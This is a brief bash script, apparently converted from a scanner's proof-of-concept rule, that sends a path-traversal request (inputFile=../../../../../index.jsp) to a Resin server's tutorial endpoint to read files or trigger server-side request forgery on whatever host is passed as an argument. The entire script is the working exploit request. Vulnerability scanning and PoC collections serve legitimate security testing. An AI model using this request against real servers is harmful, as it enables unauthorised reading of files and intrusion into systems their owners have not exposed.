#!/bin/bash
# Converted from pocs\resin-inputfile-fileread-or-ssrf.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/resin-doc/resource/tutorial/jndi-appconfig/test?inputFile=../../../../../index.jsp"
